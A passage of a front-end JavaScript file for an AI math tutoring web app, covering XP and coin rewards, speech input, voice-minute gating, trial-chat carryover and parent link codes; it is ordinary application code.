// public/js/script.js

console.log("LOG: Mâˆ†THMâˆ†TIÎ§ AI Initialized");

// --- ES Module Imports ---
import { sleep, getGraphColor, generateSpeakableText, showToast, escapeHtml as escapeHtmlHelper, triggerConfetti } from './modules/helpers.js';
import { sessionTracker, initSessionTracking, getActiveSeconds, sendTimeHeartbeat } from './modules/session.js';
// Versioned specifier — see the note on the billing.js import below. Bump on
// every edit or returning students keep the old celebration routing for a week.
import { showLevelUpCelebration, triggerXpAnimation as _triggerXpAnimation, updateGamificationDisplay as _updateGamificationDisplay, fetchAndDisplayLeaderboard, loadQuestsAndChallenges, showTutorUnlockCelebration, showUnlockProximityTeaser, processGamificationEvents, processBadgeAward, showNextActionSuggestion } from './modules/gamification.js?v=20261207';
import { registerTurn as comboRegisterTurn, resetCombo } from './modules/comboMeter.js';
import { initIdentityChip, updateIdentityChip } from './modules/identityChip.js';
import './modules/statusCard.js?v=8'; // registers window.openStatusCard (Progress button)
// Versioned specifier — see the note on the billing.js import below. Without
// it the try-on preview fix below would not reach a returning student for a
// week: /js/** is served max-age=604800, and bumping script.js's own ?v= does
// not change this import's URL, which is what the browser caches.
import './modules/shop.js?v=20261106ta'; // registers window.openShop (cosmetics shop)
import { showCoinReward } from './modules/coinFx.js?v=20261207'; // coin fly-in + count-up + chime
import { resolveAvatarUrl } from './modules/avatarResolver.js';
import { applyCosmetics } from './modules/cosmeticsApply.js';
// Versioned specifier: /js/** is served with max-age=604800, and bumping
// script.js's own ?v= does NOT reach its imports — the import URL is what the
// browser caches. Without this, a returning student keeps the old billing.js
// (and the old free-time pill position) for up to a week. Bump on every edit.
import { checkBillingStatus, updateFreeTimeIndicator, showUpgradePrompt, initiateUpgrade, showManageSubscription } from './modules/billing.js?v=20261207';
import { audioState, audioQueue, playAudio, processAudioQueue, pauseAudio, resumeAudio, restartAudio, stopAudio, changePlaybackSpeed, resetAudioState, updateAudioControls } from './modules/audio.js';
import { createIepSystem } from './modules/iep.js';
import { applyAgeTier, getTierPlaybackRate, getTierSpeechAutoStop, getTierAutoReadAloud, getVoiceDefaults } from './modules/age-tier.js';
import { createAssessmentSystem } from './modules/assessment.js';
// Whiteboard is shelved for beta — see modules/whiteboard.js to re-enable

// Expose billing functions globally so non-module scripts (courseCatalog.js, settings.js) can call them
window.showUpgradePrompt = showUpgradePrompt;
window.showManageSubscription = showManageSubscription;

// --- Global Variables ---
let currentUser = null;
let isPlaying = false;
let currentAudioSource = null;
let attachedFile = null;
let isRapportBuilding = false; // Track if user is in rapport building phase

// --- Message Queue State ---
let messageQueue = {
    queue: [],
    isProcessing: false,
    currentMessageId: 0
};

// Wrappers that pass currentUser to module functions
function triggerXpAnimation(message, isLevelUp, isSpecialXp) {
    _triggerXpAnimation(message, isLevelUp, isSpecialXp, currentUser);
}

// Server-awarded rewards for ONE turn — XP ladder, level-ups, coins, quest/
// challenge events, badges, combo/stat tracking. Extracted from the chat
// response handler so BOARD turns (scaffold blanks and future StudentMove
// lanes, which get the same responseData from /api/student-moves?tutor=true)
// celebrate identically to typed turns. Behavior-preserving move: the chat
// handler now calls this exactly where these blocks lived.
function applyTurnRewards(data) {
            if (data.newlyUnlockedTutors && data.newlyUnlockedTutors.length > 0) {
                showTutorUnlockCelebration(data.newlyUnlockedTutors);
            }

            // Avatar builder unlock celebration (Level 2)
            if (data.avatarBuilderUnlocked) {
                setTimeout(() => {
                    showToast('Avatar Builder unlocked! Customize your look in Settings.', 6000);
                    triggerConfetti();
                }, 2000); // Delay so it doesn't overlap with level-up celebration
            }

            // Reconcile the Tier-3 behavior earned this turn into the local user
            // so the identity chip's rank title advances live (the /user payload
            // won't refresh until reload). Mirrors the server increment in
            // xpEngine.applyXpToUser → xpLadderStats.tier3Behaviors.
            if (data.xpLadder?.tier3 > 0 && data.xpLadder.tier3Behavior) {
                if (!currentUser.xpLadderStats) currentUser.xpLadderStats = { tier3Behaviors: [] };
                if (!Array.isArray(currentUser.xpLadderStats.tier3Behaviors)) currentUser.xpLadderStats.tier3Behaviors = [];
                const behaviors = currentUser.xpLadderStats.tier3Behaviors;
                const existing = behaviors.find(b => b.behavior === data.xpLadder.tier3Behavior);
                if (existing) existing.count = (existing.count || 0) + 1;
                else behaviors.push({ behavior: data.xpLadder.tier3Behavior, count: 1 });
            }

            if (data.userXp !== undefined) {
                currentUser.level = data.userLevel;
                currentUser.xpForCurrentLevel = Math.max(0, data.userXp);
                currentUser.xpForNextLevel = data.xpNeeded;
                // The TOTAL moves too. Only level and in-level XP used to be
                // copied, so the status card's Total XP (and the drawer's) sat
                // on the page-load value while the header advanced (student
                // audit, 2026-10-15: "Total XP 3723" all session).
                if (Number.isFinite(data.userTotalXp)) {
                    currentUser.xp = data.userTotalXp;
                    const drawerTotal = document.getElementById('drawer-total-xp');
                    if (drawerTotal) drawerTotal.textContent = String(data.userTotalXp);
                    try { if (typeof window.refreshStatusCard === 'function') window.refreshStatusCard(currentUser); } catch (e) { /* card closed or not loaded */ }
                    // The rail standings strip ranks on this week's XP, so it moves too.
                    try { if (typeof window.refreshRailStandings === 'function') window.refreshRailStandings(); } catch (e) { /* strip absent */ }
                }
                updateGamificationDisplay();
                // Identity chip: refresh level ring + rank title from the fresh XP state.
                try { updateIdentityChip(currentUser); } catch (e) { console.warn('Identity chip update failed', e); }
                // Player card band: same fresh XP/level/streak, live after the turn.
                try { if (window.PlayerStatsCard) window.PlayerStatsCard.refresh(currentUser); } catch (e) { console.warn('Player card refresh failed', e); }

                // Show unlock proximity teaser (after level-up or when close)
                if (data.xpLadder?.leveledUp) {
                    setTimeout(() => showUnlockProximityTeaser(currentUser), 5000);
                }
            }

            // Coins wallet: reflect the server balance locally so the status
            // card's Coins slot shows live without a reload.
            if (data.coins !== undefined) {
                if (!currentUser.wallet) currentUser.wallet = {};
                currentUser.wallet.coins = data.coins;
                // Reflect the balance immediately ONLY when nothing was awarded.
                // If coins WERE awarded, leave the counter on its old value so the
                // coinFx count-up below can tick it up to the new total.
                if (!(data.coinsAwarded > 0)) updateGamificationDisplay();
            }

            // Coins earned this turn (e.g. a level-up) — make it VISIBLE: coins
            // fly to the counter, it ticks up, and a cha-ching plays.
            if (data.coinsAwarded > 0) {
                try {
                    const sendBtn = document.getElementById('send-button') || document.getElementById('sendBtn');
                    let origin;
                    if (sendBtn) {
                        const r = sendBtn.getBoundingClientRect();
                        origin = { x: r.left + r.width / 2, y: r.top + r.height / 2 };
                    }
                    // Delay a beat so it lands after the XP/level-up flourish.
                    setTimeout(() => showCoinReward(data.coinsAwarded, origin, data.coins), 600);
                } catch (e) { console.warn('Coin reward FX failed', e); }
            }

            // Combo meter: advance/cool off the verified problem result (D1).
            // null on neutral turns → the combo holds. No XP is attached (v1).
            try { comboRegisterTurn(data.problemResult); } catch (e) { console.warn('Combo meter failed', e); }

            // Session stats tracker update
            if (data.problemResult && typeof window.trackProblemAttempt === 'function') {
                const isCorrect = data.problemResult === 'correct';
                window.trackProblemAttempt(isCorrect);
            }
            // XP Ladder display
            if (data.xpLadder) {
                const xp = data.xpLadder;

                if (xp.leveledUp) {
                    triggerXpAnimation(`LEVEL UP! Level ${data.userLevel}`, true, false);
                }

                if (xp.tier3 > 0 && xp.tier3Behavior) {
                    const behaviorLabels = {
                        'explained_reasoning': 'Great reasoning!',
                        'caught_own_error': 'Self-correction!',
                        'strategy_selection': 'Smart strategy!',
                        'persistence': 'Perseverance!',
                        'transfer': 'Knowledge transfer!',
                        'taught_back': 'Teaching mastery!'
                    };
                    const label = behaviorLabels[xp.tier3Behavior] || 'Exceptional!';
                    // Every surface shows the turn's TOTAL — the toast used to
                    // show only this tier while the chat chip and the XP bar
                    // showed the total ("+5 XP Correct!" beside "+7 XP", QA
                    // handoff 2026-10-14 §4). The label names the reason.
                    const shown = xp.total || xp.tier3;
                    triggerXpAnimation(`+${shown} XP - ${label}`, false, true);

                    if (typeof window.showXpNotification === 'function') {
                        window.showXpNotification(shown, label);
                    }
                } else if (xp.tier2 > 0) {
                    const tier2Label = xp.tier2Type === 'clean' ? 'Clean solution!' : 'Correct!';
                    if (typeof window.showXpNotification === 'function') {
                        window.showXpNotification(xp.total || xp.tier2, tier2Label);
                    }
                }

                // Thinking Streak — consecutive turns that earned reasoning (tier-3
                // behavior) XP. Rewards SUSTAINED REASONING, not correctness: a
                // tier-2-only (correct, no reasoning credit) turn is neutral, while a
                // turn that earns no performance/behavior XP breaks the streak. No XP
                // number is shown here — the streak is a callout only, so the display
                // never diverges from the server-authoritative XP totals.
                if (xp.tier3 > 0) {
                    window.__thinkingStreak = (window.__thinkingStreak || 0) + 1;
                    if (window.__thinkingStreak >= 2) {
                        triggerXpAnimation(`🔥 Thinking Streak x${window.__thinkingStreak}`, false, true);
                    }
                } else if (xp.tier2 === 0) {
                    window.__thinkingStreak = 0;
                }

                // Inline XP attribution chip — show "+N XP — reason" in the chat message.
                // EARNED moments only (owner, 2026-07-29): tier-1 participation
                // XP still accrues server-side, but announcing "+3 XP" on every
                // breath made real rewards invisible. A chip appears only when
                // the turn earned performance (tier 2) or behavior (tier 3) XP.
                if (xp.tier2 > 0 || xp.tier3 > 0) {
                    const messageElements = document.querySelectorAll('.message.ai');
                    const latestMessage = messageElements[messageElements.length - 1];
                    if (latestMessage && !latestMessage.querySelector('.xp-chip')) {
                        const chip = document.createElement('div');
                        chip.className = 'xp-chip';
                        let chipText = `+${xp.total} XP`;
                        if (xp.tier3 > 0 && xp.tier3Behavior) {
                            const reasons = {
                                'explained_reasoning': 'showed reasoning',
                                'caught_own_error': 'self-corrected',
                                'strategy_selection': 'smart strategy',
                                'persistence': 'perseverance',
                                'transfer': 'knowledge transfer',
                                'taught_back': 'taught it back',
                            };
                            chipText += ` \u2014 ${reasons[xp.tier3Behavior] || 'exceptional'}`;
                        } else if (xp.tier2 > 0) {
                            chipText += xp.tier2Type === 'clean' ? ' \u2014 clean solve' : ' \u2014 correct';
                        }
                        chip.textContent = chipText;
                        latestMessage.appendChild(chip);
                    }
                }

                if ((xp.tier1 > 0 || xp.tier2 > 0 || xp.tier3 > 0) && window.MathMatixSurvey) {
                    window.MathMatixSurvey.trackProblemSolved();
                }
            } else if (data.specialXpAwarded) {
                const isLevelUp = data.specialXpAwarded.includes('LEVEL_UP');
                triggerXpAnimation(data.specialXpAwarded, isLevelUp, !isLevelUp);
            }
            // Gamification events (quest/challenge completions from server)
            if (data.gamification) {
                processGamificationEvents(data.gamification, data.coins);

                // Streak freeze notification
                if (data.gamification.streakFreezeUsed) {
                    setTimeout(() => {
                        showToast(`Your streak was saved! Weekly freeze used to protect your streak.`, 'success', 6000);
                    }, 1500);
                }

                // Streak lost notification
                if (data.gamification.streakLost && data.gamification.streakLost >= 3) {
                    setTimeout(() => {
                        showToast(`Your ${data.gamification.streakLost}-day streak ended. Start a new one today!`, 'warning', 6000);
                    }, 1500);
                }
            }

            // Comeback: right after a miss on the same problem. The moment we most
            // want a student to feel — the mistake is where the points come from.
            // Server-decided (persist.js), so it never fires on a first-try solve.
            if (data.comeback) {
                const aiMessages = document.querySelectorAll('.message.ai');
                const latest = aiMessages[aiMessages.length - 1];
                if (latest && !latest.querySelector('.comeback-chip')) {
                    const stamp = document.createElement('div');
                    stamp.className = 'comeback-chip';
                    stamp.textContent = '\u{1F4AA} Comeback! You fixed your mistake.';
                    latest.appendChild(stamp);
                }
                triggerXpAnimation('\u{1F4AA} Comeback!', false, true);
            }

            // Badge award celebration (from mastery chat)
            if (data.badgeAwarded) {
                processBadgeAward(data.badgeAwarded);
            }
}
window.mmApplyTurnRewards = applyTurnRewards;
function updateGamificationDisplay() {
    _updateGamificationDisplay(currentUser);
}

// Handle audio ended event from audio module (hands-free auto-listen)
// Note: recognition/isRecognizing are set up inside DOMContentLoaded, so
// we use window._speechRecognition as a bridge
document.addEventListener('audioPlaybackEnded', () => {
    if (currentUser?.preferences?.handsFreeModeEnabled && audioQueue.length === 0) {
        const recog = window._speechRecognition;
        // Skip auto-listen if a network error was recently encountered
        if (recog && recog.instance && !recog.isActive && !recog.networkErrorActive) {
            try {
                recog.instance.start();
                recog.isActive = true;
                const micBtn = document.getElementById('mic-button');
                if (micBtn) micBtn.innerHTML = '<i class="fas fa-stop-circle"></i>';
            } catch(e) {
                console.error("Auto-listen could not be started:", e);
                showToast('Auto-listen could not start. Tap the mic to try again.', 3500);
            }
        }
    }
});

// Session tracking, helpers, audio, gamification, and billing are now
// imported from ES modules (see imports at top of file)

// Helpers, gamification, billing functions imported from modules above

// --- Main Application Logic ---
// The student's initial in a circle: the avatar when there is no picture, or
// when the picture fails to load. The initial is escaped — a first name is user text.
function userInitialBadge(user) {
    const ch = String((user && user.firstName) || '?').charAt(0) || '?';
    const safe = ch.replace(/[&<>"']/g, '?');
    return `<div style="width: 40px; height: 40px; border-radius: 50%; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); display: flex; align-items: center; justify-content: center; color: white; font-weight: bold; font-size: 18px;">${safe}</div>`;
}

// The browser's IANA timezone, sent with the greeting so "good morning" is the
// student's morning. Undefined when the browser will not say.
function browserTimezone() {
    try { return Intl.DateTimeFormat().resolvedOptions().timeZone || undefined; } catch { return undefined; }
}

document.addEventListener("DOMContentLoaded", () => {
    // --- Element Caching ---
    const chatBox = document.getElementById("chat-messages-container");
    const userInput = document.getElementById("user-input");
    const sendBtn = document.getElementById("send-button");
    const micBtn = document.getElementById("mic-button");
    const attachBtn = document.getElementById("attach-button");
    const fileInput = document.getElementById("file-input");
    const thinkingIndicator = document.getElementById("thinking-indicator");
    const settingsBtn = document.getElementById("open-settings-modal-btn");
    const settingsModal = document.getElementById("settings-modal");
    const closeSettingsBtn = document.getElementById("close-settings-modal-btn");
    const changeTutorBtn = document.getElementById('change-tutor-btn');
    const stopAudioBtn = document.getElementById('stop-audio-btn');
    const pauseAudioBtn = document.getElementById('pause-audio-btn');
    const restartAudioBtn = document.getElementById('restart-audio-btn');
    const speedBtn = document.getElementById('speed-btn');
    const speedDropdown = document.getElementById('speed-dropdown');
    const speedControlContainer = document.getElementById('speed-control-container');
    const fullscreenDropzone = document.getElementById('app-layout-wrapper');
    const studentLinkCodeValue = document.getElementById('student-link-code-value');
    const shareProgressHeaderBtn = document.getElementById('share-progress-header-btn');
    const equationModal = document.getElementById('equation-modal');
    const openEquationBtn = document.getElementById('insert-equation-btn');
    const closeEquationBtn = document.getElementById('close-equation-modal');
    const cancelEquationBtn = document.getElementById('cancel-latex-eq');
    const insertLatexBtn = document.getElementById('insert-latex-eq');
    const mathEditor = document.getElementById('math-editor');

    const whiteboardPanel = document.getElementById('whiteboard-panel');
    const closeWhiteboardBtn = document.getElementById('close-whiteboard-btn');
    const drawItOutBtn = document.getElementById('draw-it-out-btn');

    // --- Speech Recognition ---
    const SpeechRecognition = window.SpeechRecognition || window.webkitSpeechRecognition;
    let recognition;
    let isRecognizing = false;
    let messageIndexCounter = 0; // Track message index for reactions

    // Expose speech recognition state for audio module's hands-free auto-listen
    window._speechRecognition = { instance: null, isActive: false, networkErrorActive: false };

    let speechNetworkRetries = 0;
    const SPEECH_MAX_RETRIES = 2;
    const SPEECH_RETRY_BASE_MS = 1500;
    let speechRetryTimer = null;

    if (SpeechRecognition) {
        recognition = new SpeechRecognition();
        recognition.continuous = true;         // Keep listening until user stops
        recognition.lang = 'en-US';
        recognition.interimResults = true;     // Show words as they're spoken
        recognition.maxAlternatives = 1;
        window._speechRecognition.instance = recognition;

        // Track finalized text so interim results can preview without duplication
        let _speechFinalizedText = '';
        let _speechSilenceTimer = null;
        const SPEECH_AUTO_STOP_MS = getTierSpeechAutoStop(); // Age-tier-aware: K-2=5s, 3-5=4s, 6-8+=3s

        recognition.onresult = (event) => {
            // Reset silence auto-stop timer on every result
            clearTimeout(_speechSilenceTimer);
            _speechSilenceTimer = setTimeout(() => {
                // No new speech for 3s — auto-stop and keep text
                if (isRecognizing) {
                    try { recognition.stop(); } catch {}
                }
            }, SPEECH_AUTO_STOP_MS);

            let finalTranscript = '';
            let interimTranscript = '';
            for (let i = 0; i < event.results.length; i++) {
                const result = event.results[i];
                if (result.isFinal) {
                    finalTranscript += result[0].transcript;
                } else {
                    interimTranscript += result[0].transcript;
                }
            }

            // Update finalized text and show interim preview
            if (finalTranscript) {
                _speechFinalizedText = finalTranscript;
            }
            userInput.textContent = _speechFinalizedText + interimTranscript;

            // Successful result — reset network retry counter
            speechNetworkRetries = 0;
            window._speechRecognition.networkErrorActive = false;
        };
        recognition.onerror = (event) => {
            console.error("Speech recognition error:", event.error);

            if (event.error === 'not-allowed') {
                isRecognizing = false;
                window._speechRecognition.isActive = false;
                if (micBtn) micBtn.innerHTML = '<i class="fas fa-microphone"></i>';
                showToast('Microphone access denied. Please check your browser permissions.', 5000);
            } else if (event.error === 'network') {
                isRecognizing = false;
                window._speechRecognition.isActive = false;
                if (micBtn) micBtn.innerHTML = '<i class="fas fa-microphone"></i>';
                window._speechRecognition.networkErrorActive = true;

                if (speechNetworkRetries < SPEECH_MAX_RETRIES) {
                    speechNetworkRetries++;
                    const delay = SPEECH_RETRY_BASE_MS * speechNetworkRetries;
                    clearTimeout(speechRetryTimer);
                    speechRetryTimer = setTimeout(() => {
                        try {
                            recognition.start();
                            isRecognizing = true;
                            window._speechRecognition.isActive = true;
                            if (micBtn) micBtn.innerHTML = '<i class="fas fa-stop-circle"></i>';
                        } catch (e) {
                            // recognition may already be started or unavailable
                            isRecognizing = false;
                            window._speechRecognition.isActive = false;
                        }
                    }, delay);
                } else {
                    // All retries exhausted — inform user once
                    speechNetworkRetries = 0;
                    showToast('Speech recognition unavailable. Check your connection and try again.', 5000);
                }
            } else if (event.error === 'no-speech') {
                // Silence timeout — not a real error, no toast needed
            } else if (event.error !== 'aborted') {
                isRecognizing = false;
                window._speechRecognition.isActive = false;
                if (micBtn) micBtn.innerHTML = '<i class="fas fa-microphone"></i>';
                showToast('Speech recognition error. Please try again.', 3000);
            }
        };
        recognition.onend = () => {
            isRecognizing = false;
            window._speechRecognition.isActive = false;
            clearTimeout(_speechSilenceTimer);
            _speechFinalizedText = '';
            if (micBtn) {
                micBtn.innerHTML = '<i class="fas fa-microphone"></i>';
                micBtn.classList.remove('mic-recording');
                micBtn.title = 'Voice Input';
            }
        };
    }

    // --- Watermark Helper Function ---
    /**
     * Toggle 'empty' class on chat container for logo watermark
     * Shows watermark at higher opacity when no messages, lower when messages exist
     */
    function updateChatWatermark() {
        if (!chatBox) return;

        const messages = chatBox.querySelectorAll('.message-container, .message');

        if (messages.length === 0) {
            chatBox.classList.add('empty');
        } else {
            chatBox.classList.remove('empty');
        }
    }

    // --- IEP Accommodation System (see modules/iep.js) ---
    const iep = createIepSystem({
        playAudio,
        generateSpeakableText,
        getCurrentUser: () => currentUser,
    });
    const { applyIepAccommodations, handleIepResponseFeatures, handleIepGoalUpdates, showBreakOverlay } = iep;

    // Break button in toolbar — available to all students
    const breakToolbarBtn = document.getElementById('break-toolbar-btn');
    if (breakToolbarBtn) {
        breakToolbarBtn.addEventListener('click', showBreakOverlay);
    }

    // --- Core Functions ---
    async function initializeApp() {
        try {
            const userRes = await fetch('/user', { credentials: 'include' });
            if (!userRes.ok) throw new Error('Not authenticated');
            const data = await userRes.json();
            currentUser = data.user;
            // Expose the loaded user globally so modules that read window.currentUser
            // (status card modal, identity chip, resume card, guided path, shop) see
            // real data on chat.html. Same object reference, so the in-place XP/level
            // updates after each chat turn stay live without re-mirroring.
            window.currentUser = currentUser;
            if (!currentUser) throw new Error('User not found');
            if (currentUser.needsProfileCompletion) return window.location.href = "/complete-profile.html";
            if (!currentUser.selectedTutorId && currentUser.role === 'student') return window.location.href = '/pick-tutor.html';
            // Avatar selection is no longer part of onboarding — users get a default
            // and unlock the avatar builder at Level 2

            // Initialize session time tracking (pass getter for currentUser)
            initSessionTracking(() => currentUser);

            // Check billing status (free tier remaining time). The promise is
            // handed to the voice gate below, which needs the AI-minute balance
            // to decide whether voice is available — reading window._billingStatus
            // there would race this fetch.
            const billingReady = checkBillingStatus();

            // Wire up "Manage Subscription" button in hamburger menu
            const manageSubLink = document.getElementById('manage-subscription-link');
            if (manageSubLink) {
                manageSubLink.addEventListener('click', () => {
                    const menu = document.getElementById('header-dropdown-menu');
                    if (menu) menu.classList.remove('is-open');
                    showManageSubscription();
                });
            }

            // Gate Voice Tutor entry points on the AI-minute balance
            gateVoiceTutorButton(currentUser, billingReady);

            // Show upgrade success toast if redirected from Stripe
            const urlParams = new URLSearchParams(window.location.search);
            if (urlParams.get('upgraded') === 'true') {
                showToast('Welcome to Premium! Unlimited tutoring unlocked.', 5000);
                window.history.replaceState({}, '', window.location.pathname);
            }

            // Apply IEP accommodations on load (reduced distraction, high contrast, etc.)
            applyIepAccommodations(currentUser);

            // Apply age-adaptive UI tier (larger buttons/text for younger students)
            applyAgeTier(currentUser);

            // Set age-tier voice defaults (web speech rate for COPPA fallback)
            window._ageTierWebSpeechRate = getVoiceDefaults().webSpeechRate;

            // WHITEBOARD SHELVED FOR BETA
            // initializeWhiteboard();
            setupChatUI();
            // One-time DOB collection for existing students (age gates ran
            // blind while the DOB writers were broken — see utils/dob.js).
            maybeShowDobPrompt();
            updateChatWatermark(); // Initialize watermark state (chat starts empty)
            await fetchAndDisplayParentCode();

            // --- TRIAL CHAT SESSION CARRYOVER ---
            // If the user just signed up from a trial chat on the landing page,
            // restore their conversation so it continues seamlessly.
            const trialState = (function() {
                try {
                    const raw = StorageUtils.local.getItem('mathmatix_trial_chat');
                    if (!raw) return null;
                    const state = JSON.parse(raw);
                    // Expire after 1 hour
                    if (Date.now() - state.timestamp > 60 * 60 * 1000) {
                        StorageUtils.local.removeItem('mathmatix_trial_chat');
                        return null;
                    }
                    return state;
                } catch (e) { return null; }
            })();

            // Carry over only a trial the visitor actually USED. The landing
            // page greets on load and saves that greeting, so a returning
            // student who merely passed through the homepage arrived with a
            // one-message "trial" — which replaced their real welcome (and
            // with it Starting Point, Growth Check, review warm-up, teacher-
            // assigned work and the returning-student continuity) for an hour
            // after every visit.
            const trialWasUsed = !!(trialState && Array.isArray(trialState.history)
                && trialState.history.some(m => m && m.role === 'user' && String(m.content || '').trim()));
            if (trialState && !trialWasUsed) StorageUtils.local.removeItem('mathmatix_trial_chat');
            if (trialWasUsed) {
                // Persist the trial conversation server-side FIRST, so the tutor
                // actually has it as context on the next turn — not just a visual
                // replay. Fails soft: if seeding errors, we still show the UI
                // (same behavior as before, just without model-side memory).
                try {
                    await csrfFetch('/api/conversations/seed-trial', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({
                            tutorId: trialState.tutorId,
                            history: trialState.history
                        })
                    });
                } catch (seedErr) {
                    console.warn('Trial seed failed; continuing with UI-only replay', seedErr);
                }

                // Inject trial messages into the chat UI
                trialState.history.forEach(function(msg) {
                    appendMessage(msg.content, msg.role === 'user' ? 'user' : 'ai');
                });
                // Clear trial state so it doesn't replay
                StorageUtils.local.removeItem('mathmatix_trial_chat');
                // Skip the returning user modal — they already have context
                // and skip the welcome message since chat is populated
                await fetchAndDisplayLeaderboard();
                await loadQuestsAndChallenges();
                setTimeout(() => showDefaultSuggestions(), 1000);
                return; // Skip the rest of initializeApp
            }

            // The resume card ("What do you want to work on today?") used to be
            // injected here, above the welcome. It made the student pick from a
            // menu before the tutor had said anything; the AI welcome already
            // opens the session. Chat now starts with the welcome itself.

            // Always start with a fresh AI welcome. Returning users get a
            // context-aware greeting that references their last session.
            // Past conversations are accessible via the sidebar.
            await getWelcomeMessage();

            await fetchAndDisplayLeaderboard();
            await loadQuestsAndChallenges();

            // Show default suggestions after welcome message
            setTimeout(() => showDefaultSuggestions(), 1000);
        } catch (error) {
            console.error("Initialization failed, redirecting to login.", error);
            window.location.href = "/login.html";
        }
    }
    
    // WHITEBOARD SHELVED FOR BETA — see modules/whiteboard.js


  // ============================================

    /**
     * Gate the Voice Tutor buttons on the AI-minute balance.
     *
     * Voice used to be premium-only. It is now open to every 13+ student and
     * spends the same monthly AI-minute pool as text tutoring — so the lock
     * appears only when that pool is empty, which is the same wall text chat
     * hits. Because voice streams continuously it drains the pool noticeably
     * faster than typing, so students with a metered balance get the remaining
     * minutes in the tooltip rather than discovering it mid-call.
     *
     * Server-side truth: hasVoiceAccess() in middleware/usageGate.js, enforced
     * on the HTTP mounts and again on the WebSocket upgrade. This is a mirror.
     *
     * There are TWO entry points into voice: the sidebar button
     * (#sidebar-voice-tutor-btn) and the composer headset (#voice-mode-btn).
     * voice-mode.js bows out of a locked click expecting an upgrade-prompt
     * handler here, so BOTH must get one — otherwise the composer headset is a
     * dead button for out-of-minutes users (no toggle, no prompt, no feedback).
     */
    async function gateVoiceTutorButton(user, billingReady) {
        const sidebarBtn = document.getElementById('sidebar-voice-tutor-btn');
        const composerBtn = document.getElementById('voice-mode-btn');
        const lock = document.getElementById('voice-tutor-lock');
        if (!lock || (!sidebarBtn && !composerBtn)) return;

        let billing = null;
        try { billing = await billingReady; } catch (_) { /* fall through to open */ }
        billing = billing || window._billingStatus || null;

        // Unknown balance (status fetch failed, billing disabled pre-launch) →
        // leave voice open. The server still enforces; a failed status call must
        // not lock a paying student out of a feature they have.
        if (!billing || billing.billingEnabled === false || billing.unmetered) return;

        const secondsRemaining = billing.usage ? billing.usage.secondsRemaining : null;
        if (secondsRemaining === null || secondsRemaining === undefined || !isFinite(secondsRemaining)) return;

        if (secondsRemaining > 0) {
            // Voice is available — surface the burn rate instead of a lock.
            const minutes = Math.floor(secondsRemaining / 60);
            const budget = `${minutes} AI minute${minutes === 1 ? '' : 's'} left this month (voice uses them faster than typing)`;
            if (sidebarBtn) sidebarBtn.title = `Voice Tutor — ${budget}`;
            if (composerBtn) composerBtn.title = `Voice chat — ${budget}`;
            return;
        }

        // Out of minutes: show the shared lock and intercept clicks on every
        // entry point with the upgrade prompt. The shared lock being visible is
        // also what tells voice-mode.js to stand down (it checks it at click time).
        lock.style.display = '';

        const interceptWithUpgrade = (el) => {
            if (!el) return;
            el.addEventListener('click', (e) => {
                e.preventDefault();
                showUpgradePrompt({
                    usageLimitReached: true,
                    feature: 'Voice chat',
                    tier: user.subscriptionTier || 'free',
                    upgradeRequired: true
                });
            });
        };

        const outOfMinutes = "You're out of AI minutes — upgrade, or wait for your reset";
        if (sidebarBtn) {
            // Dim the sidebar row to read as locked (it has room for it).
            sidebarBtn.style.opacity = '0.65';
            sidebarBtn.style.cursor = 'default';
            sidebarBtn.title = `Voice Tutor — ${outOfMinutes}`;
        }
        if (composerBtn) {
            composerBtn.title = `Voice chat — ${outOfMinutes}`;
        }

        interceptWithUpgrade(sidebarBtn);
        interceptWithUpgrade(composerBtn);
    }

    function setupChatUI() {
        updateGamificationDisplay();
        // Identity chip (level ring + rank title) in the chat header.
        try { initIdentityChip(currentUser); } catch (e) { console.warn('Identity chip init failed', e); }
        // Apply any equipped cosmetics (no-op until the student equips something).
        try { applyCosmetics(currentUser); } catch (e) { console.warn('Apply cosmetics failed', e); }
        // Full-body character in the right-hand workspace card ("this is me").
        // Falls back to a "Choose your character" CTA when none is chosen.
        try {
            const avatarPanel = document.getElementById('sidebar-avatar-panel');
            if (avatarPanel && window.AvatarFullBody) {
                avatarPanel.innerHTML = window.AvatarFullBody.html(currentUser, { size: 'md' });
            }
            const playerName = document.getElementById('cr-player-name');
            if (playerName) playerName.textContent = currentUser.firstName || '';
            // Enrich the card into a stats band + expand-up progress panel.
            // Instant stats come from currentUser; the panel and accuracy/solved
            // chips lazy-load from /api/student/progress/summary on first paint.
            if (window.PlayerStatsCard) window.PlayerStatsCard.init(currentUser);
        } catch (e) { console.warn('Player card render failed', e); }

        // Sidebar coin counter → shop (closes the earn→spend loop right where
        // students watch their balance grow).
        const coinsBtn = document.getElementById('sidebar-coins-btn');
        if (coinsBtn && !coinsBtn.dataset.wired) {
            coinsBtn.dataset.wired = '1';
            coinsBtn.addEventListener('click', () => {
                if (typeof window.openShop === 'function') window.openShop();
            });
        }
    }

    
    async function fetchAndDisplayParentCode() {
        if (currentUser.role === 'student' && studentLinkCodeValue) {
            // Show the stored code only while it is still usable. Once a parent
            // has used it (parentLinked) the server will mint a fresh one on
            // request; showing the spent code left a second parent copying a
            // code that could only ever answer "already linked".
            if (currentUser.studentToParentLinkCode && currentUser.studentToParentLinkCode.code && !currentUser.studentToParentLinkCode.parentLinked) {
                studentLinkCodeValue.textContent = currentUser.studentToParentLinkCode.code;
                // Make it clickable to copy
                studentLinkCodeValue.style.cursor = 'pointer';
                studentLinkCodeValue.onclick = () => {
                    navigator.clipboard.writeText(currentUser.studentToParentLinkCode.code);
                    showToast('Code copied to clipboard!', 3500);
                };
            } else {
                // No code exists, generate one
                try {
                    const res = await csrfFetch('/api/student/generate-link-code', {
                        method: 'POST',
                        credentials: 'include'
                    });
                    const data = await res.json();
                    if (data.success && data.code) {
                        studentLinkCodeValue.textContent = data.code;
                        // Update currentUser object
                        currentUser.studentToParentLinkCode = { code: data.code, parentLinked: false };
                        // Make it clickable to copy
                        studentLinkCodeValue.style.cursor = 'pointer';
                        studentLinkCodeValue.onclick = () => {
                            navigator.clipboard.writeText(data.code);
                            showToast('Code copied to clipboard!', 3500);
                        };
                    } else {
                        studentLinkCodeValue.textContent = "Error generating code";
                    }
                } catch (err) {
                    console.error('Error generating parent link code:', err);
                    studentLinkCodeValue.textContent = "Error generating code";
                }
            }
        }
    }

    /**
     * Check rapport building status
     * Sets global isRapportBuilding flag
     */
    async function checkRapportStatus() {
        try {
            const res = await fetch('/api/rapport/status', { credentials: 'include' });
            if (res.ok) {
                const data = await res.json();
                isRapportBuilding = !data.rapportComplete;
                console.log('[Rapport] Status:', data);
                return data;
            }
        } catch (error) {
